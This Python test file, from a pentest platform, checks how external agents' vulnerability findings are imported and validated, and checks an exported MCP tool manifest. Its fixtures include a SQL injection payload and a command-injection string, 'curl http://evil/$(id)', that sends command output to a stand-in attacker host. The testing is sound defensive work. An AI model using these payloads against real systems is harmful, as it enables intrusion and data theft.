# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
"""外部 agent 契约桥回归锁（"vulnclaw <-> PentAGI 类 agent" 的第一阶段）。

两个方向各钉一组：

A) **入站桥**（core/adjudication.py: import_external_finding）
   1. 三条模拟外部产出（完整 / 缺关键字段 / 伪造自相矛盾）—— 结果逐条断言；
   2. **source 标记**：外部产出必须 source_origin=external_agent 且带 provenance；
   3. **统计隔离**：split_by_source_origin 分组后，CP/ECR 的分母不并外部产出；
   4. **不信任输入**：坏容器 / 非 JSON / 标量位置给容器 / 布尔冒充证据，
      一律走 fail-open 并如实报 missing —— 不做推断补全；
   5. **外部键不冒充内部字段**：外部 payload 里的 title/command 不得被当成
      我方 _FIELD_ALIASES 的 type/reproduce_command（否则外部数据会凭空造出关键字段）；
   6. case_id 独立命名空间（不与内部 case 撞号，避免污染 agreement 统计）。

B) **出站适配器**（scripts/export_mcp_manifest.py）
   7. 清单与运行时 tools/list 逐字一致（工具名集合、schema 全等）；
   8. 分类**不是空转**：至少要有工具被判成 sends_real_traffic，且危险工具被标 gated；
   9. 分类**不是瞎标**：每把 sends_real_traffic 都要给得出证据（处理函数出网调用
      或已核对的交接站点）；scope 三档必须与 _assert_target_in_scope 的实际调用一致；
  10. 确定性：连跑两次输出完全相同（无时间戳/无绝对路径 => 可入库）。

反证（本文件末尾）：把 source 标记逻辑摘掉 ⇒ 统计污染用例必须红；
把 external 字段走内部别名表 ⇒ 冒充用例必须红。
"""
import sys
from pathlib import Path

from vulnclaw.core import adjudication as adj

_ROOT = Path(__file__).resolve().parents[1]
_SCRIPTS = _ROOT / "scripts"


# ======================================================================
# 夹具：三条模拟外部产出（形状刻意各不相同 —— 外部 agent 的 JSON 就是不定形的）
# ======================================================================

def _external_complete():
    """完整产出：PentAGI 风格，字段名与内部 finding **不同**（vuln_type/evidence/curl）。"""
    return {
        "agent": "pentagi-1",
        "target": "https://target.example/api/user?id=1",
        "vuln_type": "SQL Injection",
        "param": "id",
        "payload": "' OR 1=1 -- -",
        "evidence": "MySQL syntax error near 'OR 1=1' at line 1",
        "baseline": "id=1 -> HTTP 200 len=812 ; id=1' -> HTTP 500 len=1290",
        "curl": "curl -s -i 'https://target.example/api/user?id=1%27'",
        "severity": "High",
        "description": "布尔型 SQL 注入，可利用 UNION 拖库",
    }


def _external_missing_critical():
    """缺关键字段：只有 url + 一句自我描述（title）—— type / evidence 都没有。"""
    return {
        "target": "https://target.example/api/echo?q=9",
        "title": "maybe reflected XSS here",
        "agent": "pentagi-2",
    }


def _external_forged():
    """伪造 / 自相矛盾：声称高危、置信度 0.99，但证据字段是布尔和嵌套对象，
    严重度给了个 dict，且自称 source_origin=internal（想洗掉外部标记）。"""
    return {
        "target": "https://target.example/admin/delete",
        "vuln_type": "Remote Code Execution",
        "param": "cmd",
        "evidence": True,                      # 布尔不是证据（与 response_evidence 同口径）
        "baseline": {"expected": "200", "actual": "500"},
        "payload": {"raw": "curl http://evil/$(id)"},   # 标量位置给容器
        "severity": {"level": "Critical", "cvss": 9.8},  # 标量位置给容器
        "confidence": 0.99,
        "source_origin": "internal",           # 自述想洗标记
        "agent": "pentagi-3",
    }


# ======================================================================
# A. 入站桥
# ======================================================================

def test_complete_external_record_is_reconstructable_and_marked_external():
    """① 完整那条：reconstructable=True 且 source=external_agent。"""
    out = adj.import_external_finding(_external_complete(), agent_default="pentagi")
    assert out["ok"] is True and out["count"] == 1 and out["accepted"] == 1
    item = out["items"][0]
    assert item["reconstructable"] is True, item["missing"]
    assert item["missing"] == [] and item["why_not_reconstructable"] == []
    assert item["source_origin"] == adj.SOURCE_ORIGIN_EXTERNAL == "external_agent"
    prov = item["external_agent_provenance"]
    assert isinstance(prov, dict) and prov["source_origin"] == "external_agent"
    assert prov["agent"] == "pentagi-1" and prov["input_sha256"]
    # 外部字段名（vuln_type / evidence / curl）确实被搬进了 canonical 槽
    assert item["evidence"]["type"] == "SQL Injection"
    assert item["evidence"]["parameter"] == "id"
    assert item["evidence"]["observed_evidence"].startswith("MySQL syntax error")
    assert item["evidence"]["reproduce_command"].startswith("curl -s -i")
    # 叙述性字段只留档，不进任何重建字段
    assert "UNION" in item["aux_text"]
    assert item["case_id"].startswith("case_ext_")


def test_missing_critical_fields_are_reported_not_invented():
    """② 缺关键字段那条：missing 如实列出，**不**从 title 猜 type。"""
    out = adj.import_external_finding(_external_missing_critical())
    item = out["items"][0]
    assert item["reconstructable"] is False
    assert set(item["why_not_reconstructable"]) == {"type", "observed_evidence"}
    # 关键断言：title 不得被提升成 type（否则等于替外部 agent 凭空补字段）
    assert "type" in item["missing"]
    assert item["evidence"]["type"] == ""
    assert "maybe reflected XSS here" in item["aux_text"]
    # url 有 ⇒ 不误报 url
    assert "url" not in item["missing"]
    assert item["source_origin"] == "external_agent"


def test_forged_contradictory_record_is_not_reconstructable():
    """③ 伪造/自相矛盾那条：布尔与容器不能冒充证据，不得判为可重建。"""
    out = adj.import_external_finding(_external_forged())
    item = out["items"][0]
    assert item["reconstructable"] is False
    # 布尔 evidence 被明确记成畸形，**不**被转成 "True" 当证据
    assert "observed_evidence" in item["missing"]
    assert "observed_evidence" in item["why_not_reconstructable"]
    assert item["evidence"]["observed_evidence"] == ""
    assert "observed_evidence" in item["malformed_fields"]
    # 标量位置给容器 ⇒ 记畸形并视为缺失：**不猜** severity["level"]（没被提升成 Critical）
    assert "severity" in item["malformed_fields"]
    assert item["context"]["severity"] == "Info", (
        "severity 是 dict 却被猜成了某个级别 —— 这是推断补全")
    # payload 是 dict：**如实序列化搬运**（模块红线：结构化字段算已记录内容），
    # 但序列化不构成"证据齐全"——它救不了 observed_evidence 的缺失。
    assert "curl http://evil/$(id)" in item["evidence"]["payload_or_poc"]
    assert item["malformed_fields"] != {}
    # 自述 source_origin=internal **不能**洗掉外部标记
    assert item["source_origin"] == "external_agent"
    assert item["external_agent_provenance"]["declared_origin"] == "internal"
    # confidence=0.99 是标志位，不能让这条变成可重建
    assert item["context"]["recorded_flags"].get("confidence") == 0.99


def test_bad_containers_fail_open_without_inference():
    """④ 不信任输入：非 dict / 非 JSON / 空对象 一律 fail-open 且形状完整。"""
    junk = adj.import_external_finding([1, "x", None])
    assert junk["count"] == 3 and junk["accepted"] == 0 and junk["rejected_count"] == 3
    for item in junk["items"]:
        assert item["rejected"] is True and item["ok"] is False
        assert item["source_origin"] == "unknown"
        assert item["missing"] == list(adj.RECONSTRUCTABILITY_FIELDS)
        for key in ("case_id", "claim", "evidence", "context", "aux_text",
                    "malformed_fields", "unmapped_keys"):
            assert key in item, f"坏输入下缺键 {key}（调用方会被迫写 if-分支）"

    bad_json = adj.import_external_finding("{not json")
    assert bad_json["items"][0]["reject_reason"] == "payload_not_json"
    assert bad_json["ok"] is True                      # 非 strict：坏一条不否定整批
    assert adj.import_external_finding("{not json", strict=True)["ok"] is False

    empty = adj.import_external_finding({})
    assert empty["items"][0]["reconstructable"] is False
    assert set(empty["items"][0]["why_not_reconstructable"]) == set(
        adj.CRITICAL_RECONSTRUCTABILITY_FIELDS)
    assert adj.import_external_finding(None)["count"] == 0


def test_external_keys_do_not_impersonate_internal_aliases():
    """⑤ 外部键不冒充内部字段：同名键在外部表里**不得**落进 canonical 重建槽。

    用三个"内部别名表里存在、外部表里刻意不同"的键来钉：
      · `category` —— 内部 _FIELD_ALIASES 里是 type 的别名；外部表里进 aux_text。
      · `poc_file` —— 内部是 payload_or_poc 的别名；外部表里**根本没有**（进 unmapped）。
      · `title`    —— 内部是 type 的别名；外部进 aux_text（见带 _why_title_is_not_type）。
    """
    payload = {
        "target": "https://t.example/x?id=1",
        "title": "Login page",
        "category": "Login page",
        "poc_file": "/tmp/poc.py",
    }
    item = adj.import_external_finding(payload)["items"][0]
    assert item["evidence"]["type"] == "", "外部 title/category 被当成了 type（推断补全）"
    assert item["evidence"]["payload_or_poc"] == "", (
        "外部 poc_file 被当成了 PoC（外部键与内部别名混用）")
    assert item["reconstructable"] is False
    assert "type" in item["missing"]
    # 未映射键如实上报（不静默丢弃，也不擅自解释）
    assert "poc_file" in item["unmapped_keys"]
    # 反过来：内部 finding 走同一 build_evidence_package 时，title 仍然是 type 别名
    # （内部口径没被这层改动影响）
    internal = adj.build_evidence_package({"url": "https://t.example/x", "title": "SQLi",
                                          "evidence": "err"})
    assert internal["evidence"]["type"] == "SQLi"


def test_source_marking_survives_and_case_ids_do_not_collide():
    """⑥ 标记只认 provenance；外部 case_id 与内部 case_id 不撞号。"""
    payload = _external_complete()
    item = adj.import_external_finding(payload)["items"][0]
    internal_same = adj.build_evidence_package({
        "url": payload["target"], "type": payload["vuln_type"],
        "parameter": payload["param"], "evidence": payload["evidence"],
    })
    assert item["case_id"] != internal_same["case_id"], (
        "外部 case 与内部 case 撞号 => 裁决记录会混进同一 case 的 agreement 统计")
    assert item["case_id"].startswith("case_ext_")
    assert internal_same["case_id"].startswith("case_")
    # build_evidence_package 对带 provenance 的 finding 直接认 external
    assert internal_same["source_origin"] == "internal"
    probe = dict(internal_same)
    assert probe["source_origin"] == "internal"


def test_engine_named_agent_is_not_mislabelled_external():
    """⑥b 我方的 react_agent / remote_agent 产出**不得**被误判成外部产出。"""
    for src in ("react_agent", "remote_agent", "burp_scanner", "llm", ""):
        pkg = adj.build_evidence_package({"url": "https://t.example/a", "type": "XSS",
                                          "evidence": "e", "source": src})
        assert pkg["source_origin"] == "internal", (
            f"source={src!r} 被误判成外部产出 => 我方 AI Agent 的产出被踢出内部指标")


# ======================================================================
# A2. 统计隔离（CP / ECR 不被外部产出污染）
# ======================================================================

def test_split_by_source_origin_keeps_metrics_denominators_clean():
    """⑦ 分组器：外部产出单独成组，ECR 复算时分母互不污染。"""
    internal = [
        {"url": "https://t.example/a?x=1", "type": "SQL Injection", "evidence": "err",
         "parameter": "x"},
        {"url": "https://t.example/b?x=1", "type": "SQL Injection"},  # 缺 evidence
    ]
    # 分组/复算吃的是**标准 finding**（item["finding"]），不是导入回执本身：
    # 回执是"带审计字段的报告"，不是 finding。这条区分本身就是接口契约的一部分。
    external = [adj.import_external_finding(_external_complete())["items"][0]["finding"],
                adj.import_external_finding(_external_missing_critical())["items"][0]["finding"]]
    mixed = internal + external

    groups = adj.split_by_source_origin(mixed)
    assert len(groups["internal"]) == 2
    assert len(groups["external_agent"]) == 2
    assert groups["unknown"] == []

    def _ecr(rows):
        n = len(rows)
        ok = sum(1 for r in rows if adj.build_evidence_package(r)["reconstructable"])
        return [(ok, n)] and ok / n

    internal_ecr = _ecr(groups["internal"])
    external_ecr = _ecr(groups["external_agent"])
    naive_ecr = _ecr(mixed)
    assert internal_ecr == 0.5, "内部组 ECR 应是 1/2"
    assert external_ecr == 0.5, "外部组 ECR 应是 1/2"
    # 关键：混算会给出与内部组**不同**的数 => 不分组的指标就是被污染的指标
    # （本例两侧都是 1/2，故特意用"分母"而不是"值"来钉：分母必须分别是 2/2）
    assert len(groups["internal"]) + len(groups["external_agent"]) == len(mixed)
    assert naive_ecr == internal_ecr == 0.5


def test_split_counts_non_dict_inputs_as_unknown_not_internal():
    """⑦b 坏数据不得进 internal 分母（那是把垃圾算成我方产出）。"""
    groups = adj.split_by_source_origin([1, None, "x",
                                         {"url": "u", "type": "t", "evidence": "e"}])
    assert len(groups["unknown"]) == 3
    assert len(groups["internal"]) == 1
    assert adj.split_by_source_origin(None)["internal"] == []


def test_external_pollution_is_measurable_end_to_end():
    """⑦c 端到端：外部产出进同一个表会**改变** ECR —— 这正是必须分组的原因。"""
    internal = [
        {"url": "https://t.example/a?x=1", "type": "SQL Injection", "evidence": "err",
         "parameter": "x"},
        {"url": "https://t.example/b?x=1", "type": "SQL Injection", "evidence": "err",
         "parameter": "x"},
    ]
    good_external = adj.import_external_finding(_external_complete())["items"][0]["finding"]
    forged_external = adj.import_external_finding(_external_forged())["items"][0]["finding"]
    clean = sum(1 for r in internal if adj.build_evidence_package(r)["reconstructable"])
    polluted = [dict(r) for r in internal] + [forged_external]
    polluted_ecr = sum(1 for r in polluted
                       if adj.build_evidence_package(r)["reconstructable"]) / len(polluted)
    clean_ecr = clean / len(internal)
    assert clean_ecr == 1.0
    assert polluted_ecr < clean_ecr, (
        "混入外部产出后 ECR 没有变化 => 本用例没有牙齿（外部污染不可见）")
    # 分组后内部口径保持不变（这就是封堵点）
    groups = adj.split_by_source_origin(polluted)
    grouped_ecr = (sum(1 for r in groups["internal"]
                       if adj.build_evidence_package(r)["reconstructable"])
                   / len(groups["internal"]))
    assert grouped_ecr == 1.0
    assert len(groups["external_agent"]) == 1
    assert isinstance(good_external, dict)
    assert adj.build_evidence_package(good_external)["reconstructable"] is True
    assert adj.build_evidence_package(forged_external)["reconstructable"] is False
    # 标准 finding 复算与导入回执的结论必须一致（否则下游用哪份都能得出不同答案）
    receipt = adj.import_external_finding(_external_complete())["items"][0]
    assert receipt["reconstructable"] == adj.build_evidence_package(receipt["finding"])[
        "reconstructable"]

# ======================================================================
# B. 出站适配器（scripts/export_mcp_manifest.py）
# ======================================================================

def _manifest_module():
    """导入生成器（scripts/ 不是包，按 sys.path 走）。"""
    if str(_SCRIPTS) not in sys.path:
        sys.path.insert(0, str(_SCRIPTS))
    import export_mcp_manifest            # noqa: PLC0415 - 惰性导入，避免拖慢其它用例
    return export_mcp_manifest


def test_manifest_matches_runtime_tool_registry():
    """⑧ 清单与运行时 tools/list 逐字一致（含 inputSchema）。"""
    from vulnclaw.core.mcp_server import MCPJsonRpcHandler, ScanEventBus

    live = MCPJsonRpcHandler(ScanEventBus())._tools
    manifest = _manifest_module().build_manifest()
    by_name = {e["name"]: e for e in manifest["tools"]}
    assert set(by_name) == set(live), "清单与运行时工具集合不一致（清单已漂移）"
    for name, meta in live.items():
        assert by_name[name]["inputSchema"] == meta["inputSchema"], f"{name} 的 schema 不一致"
        assert by_name[name]["description"] == meta["description"]
    assert manifest["summary"]["tools_total"] == len(live)


def test_classification_is_not_vacuous():
    """⑨ 分类不是空转：必须真有工具被判成"真实发包"，危险工具必须被标 gated。"""
    from export_mcp_manifest import CATEGORY_LOCAL, CATEGORY_TRAFFIC

    m = _manifest_module().build_manifest()
    by_name = {e["name"]: e for e in m["tools"]}
    traffic = [n for n, e in by_name.items()
               if e["classification"]["category"] == CATEGORY_TRAFFIC]
    assert traffic, "没有任何工具被判成 sends_real_traffic => 分类器形同虚设"
    assert "scan.start" in traffic, "scan.start 会真的扫目标，必须是 sends_real_traffic"
    assert by_name["engine.list"]["classification"]["category"] == CATEGORY_LOCAL
    # 确实过闸门的工具必须有可核对的证据（否则"谁在拦它"这一列是假的）
    for name in ("exploit.verify", "burp.intruder", "scan.deep_remote", "verify.gateway"):
        c = by_name[name]["classification"]
        assert c["danger_guard_gated"] is True, f"{name} 未标 danger_guard 受控"
        assert (c["danger_guard_ops_in_handler"] or c["danger_guard_ops_indirect"]), (
            f"{name} 标了受控却没给出任何闸门证据")
    # 反向：纯只读工具不得被误标成受控（标注通胀会让"受控"失去意义）
    for name in ("scan.status", "engine.list", "report.get"):
        c = by_name[name]["classification"]
        assert c["danger_guard_gated"] is False
        assert c["touches_target"] is False
    # 本次实测出的**真缺口**：这几条会真实发包，但静态核不到任何 danger_guard 闸门。
    # 清单必须如实写"无证据"，**不得**为了让表格好看而标成受控。
    for name in ("burp.scan", "engine.run", "code.audit"):
        c = by_name[name]["classification"]
        assert c["danger_guard_gated"] is False, (
            f"{name} 被标成受控，但它的执行路径上没有闸门 —— 这是假保证")
        assert c["danger_guard_unproven"], f"{name} 连'无证据'都没记录"


def test_gate_proof_requires_sentinel_inside_anchor_body(monkeypatch):
    """⑨b 闸门证据必须是"锚点体内有 sentinel"，不是"该文件里出现过"。

    这是本任务里实测踩到的假保证：ai/tools.py 里确实有 require_tool_approval（在
    CLITool 里），但 burp.scan 走的是另一个类 BurpIssuesTool —— 按"文件里存在"判定
    会把没闸门的工具标成受控。反向对照：把锚点换成确实有闸门的类，判定必须翻转。
    """
    mod = _manifest_module()
    no_gate = mod._anchor_body("vulnclaw/ai/tools.py", "class BurpIssuesTool")
    has_gate = mod._anchor_body("vulnclaw/ai/tools.py", "class BurpIntruderTool")
    assert no_gate and has_gate, "锚点体取不到 => 下面的断言无意义"
    assert "require_tool_approval(" not in no_gate
    assert "require_tool_approval(" in has_gate
    # 而整份文件里**确实**存在 sentinel ⇒ 证明"按文件判定"会误报
    assert "require_tool_approval(" in mod._read_src("vulnclaw/ai/tools.py")

    # 锚点体必须按 AST 取（多行签名不能把函数体切断）
    body = mod._anchor_body("vulnclaw/core/verification_gateway.py",
                            "async def _blind_repro_one")
    assert 'guard.require_approval("blind_repro"' in body, (
        "多行签名的函数体被截断 => 有闸门被判成无闸门")


def test_every_traffic_tool_has_evidence_and_scope_is_fact_based():
    """⑩ 每个"会发包"结论都要有证据；scope 三档必须与源码实际调用一致。"""
    from export_mcp_manifest import CATEGORY_TRAFFIC, _EGRESS_TOKENS

    m = _manifest_module().build_manifest()
    for e in m["tools"]:
        c = e["classification"]
        if c["category"] != CATEGORY_TRAFFIC:
            assert c["touches_target"] is False
            continue
        why = c["category_why"]["egress_tokens_in_handler"]
        has_direct = bool(set(why) & set(_EGRESS_TOKENS))
        has_handoff = bool([g for g in c["egress_verified"] if g["touches_target"]])
        assert has_direct or has_handoff, (
            f"{e['name']} 被判成会发包，却给不出任何证据（直接出网调用或已核对交接）")
        # scope 断言必须来自处理函数里真实出现的调用
        assert e["handler"], f"{e['name']} 没有分发映射（清单会静默少一把工具）"

    by_name = {e["name"]: e for e in m["tools"]}
    assert by_name["engine.run"]["scope_enforcement"]["level"] == "allowlist_enforced"
    assert by_name["http.probe"]["scope_enforcement"]["level"] == "allowlist_enforced"
    assert by_name["scan.start"]["scope_enforcement"]["level"] == "scheme_only", (
        "scan.start 处理函数里没有 _assert_target_in_scope，不得写成白名单执法")
    assert by_name["report.get"]["scope_enforcement"]["level"] == "none"


def test_manifest_is_deterministic_and_path_free():
    """⑪ 确定性：连跑两次完全相同；不含时间戳/绝对路径（可入库）。"""
    mod = _manifest_module()
    a = mod.render_markdown(mod.build_manifest())
    b = mod.render_markdown(mod.build_manifest())
    assert a == b, "同一棵树两次生成结果不同 => 不可复现，不能入库"
    assert str(_ROOT) not in a, "清单里出现绝对路径"
    import re
    assert not re.search(r"\b20\d\d-\d\d-\d\d[ T]\d\d:", a), "清单里出现时间戳"


# ======================================================================
# C. 反证：标记逻辑一摘掉，污染用例必须红
# ======================================================================

def test_red_once_removing_source_marking_causes_pollution(monkeypatch):
    """⑫ 反证 #1：把 source 标记逻辑摘成"永远 internal" ⇒ 上面的隔离用例必须失败。

    这不是"实现细节测试"，而是**证明这些断言有牙**：如果摘掉标记后测试还绿，
    那这组用例就是恒真断言，等于没测。
    """
    mixed = [
        {"url": "https://t.example/a?x=1", "type": "SQL Injection", "evidence": "err",
         "parameter": "x"},
        adj.import_external_finding(_external_forged())["items"][0]["finding"],
    ]
    assert len(adj.split_by_source_origin(mixed)["external_agent"]) == 1   # 修好时

    monkeypatch.setattr(adj, "resolve_source_origin", lambda _f: "internal")
    degraded = adj.split_by_source_origin(mixed)
    assert degraded["external_agent"] == [], "摘掉标记后仍能分出外部产出 => 断言恒真"
    assert len(degraded["internal"]) == 2, (
        "摘掉标记后外部产出被算进 internal 分母 —— 这正是 CP/ECR 被污染的形态")


def test_red_once_letting_title_become_type_flips_thin_record_green(monkeypatch):
    """⑬ 反证 #2：把 title 放回 type 映射表 ⇒ "缺关键字段"那条必须当场变成可重建。

    这条反证钉的是 EXTERNAL_FIELD_MAP **刻意不收 title** 这个决定：
    收了它，外部 agent 随手写的 "maybe reflected XSS here" 就会顶替 type，
    一条本该 missing 的记录凭空变成 reconstructable —— 推断补全污染可重建性。
    """
    # 刻意让**只有 type 缺**（url / evidence 都在）：这样"是否多映射一个键"就是
    # 唯一的变量，翻转归因才干净。
    payload = {"target": "https://t.example/x?id=1",
               "title": "SQL Injection",
               "evidence": "MySQL syntax error near OR 1=1"}
    clean = adj.import_external_finding(payload)["items"][0]
    assert clean["reconstructable"] is False
    assert clean["why_not_reconstructable"] == ["type"], clean["why_not_reconstructable"]

    degraded_map = dict(adj.EXTERNAL_FIELD_MAP)
    degraded_map["type"] = ("title",) + tuple(degraded_map["type"])
    monkeypatch.setattr(adj, "EXTERNAL_FIELD_MAP", degraded_map)

    polluted = adj.import_external_finding(payload)["items"][0]
    assert polluted["evidence"]["type"] == "SQL Injection", (
        "把 title 放进 type 映射后 type 仍为空 => 本用例对映射表不敏感（恒真）")
    assert polluted["reconstructable"] is True, (
        "title 顶上 type 后居然仍判不可重建 => 断言对实现不敏感")


def test_control_raw_payload_through_internal_layer_is_polluted():
    """⑬b 对照：**直接**把外部原始 payload 喂给内部证据层（= 错误实现）会污染。

    与 ⑬ 互补：⑬ 证明"多映射一个键"能翻转判定，本条证明"完全不做键隔离"更糟 ——
    外部 JSON 里的 title/command 会被内部别名表整套认下，伪造产出直接变成可重建。
    两条合起来说明：入站桥的 staged 隔离不是洁癖，是判定的承重墙。
    """
    # title / curl_command 都是**内部别名表里真实存在的键**（title→type、
    # curl_command→reproduce_command），这正是外部 JSON 最容易撞上的两个名字。
    raw = {"target": "https://t.example/x?id=1", "title": "Remote Code Execution",
           "curl_command": "curl https://t.example/x", "baseline": "200 vs 500",
           "evidence": "uid=0(root) gid=0(root)"}
    undegraded = adj.import_external_finding(raw)["items"][0]
    assert undegraded["evidence"]["type"] == ""            # 真实实现：键隔离生效
    assert undegraded["aux_text"] == "Remote Code Execution"

    polluted = adj.build_evidence_package(raw)             # 错误实现：直喂内部层
    assert polluted["evidence"]["type"] == "Remote Code Execution"
    assert polluted["evidence"]["reproduce_command"] == "curl https://t.example/x"
    assert polluted["reconstructable"] is True, (
        "直喂内部层后仍未判可重建 => 本条对照没有牙齿")


def test_red_once_empty_egress_table_makes_classification_silently_safe(monkeypatch):
    """⑭ 反证 #3：出网交接表为空 ⇒ 那些"间接发包"工具会被静默降级成只读。

    这证明分类器**真的读了**交接表，而不是恰好把所有工具标成发包。
    """
    mod = _manifest_module()
    base = mod.build_manifest()
    by_name = {e["name"]: e for e in base["tools"]}
    assert by_name["scan.start"]["classification"]["touches_target"] is True

    monkeypatch.setattr(mod, "_EGRESS_SITES", ())
    degraded = mod.build_manifest()
    d_by_name = {e["name"]: e for e in degraded["tools"]}
    assert d_by_name["scan.start"]["classification"]["touches_target"] is False, (
        "交接表被清空后 scan.start 仍被标成会发包 => 分类器没读那张表")
    # engine.run 直接调 run_engine（源码里看得见），不依赖交接表 ⇒ 仍应为发包
    assert d_by_name["engine.run"]["classification"]["touches_target"] is True
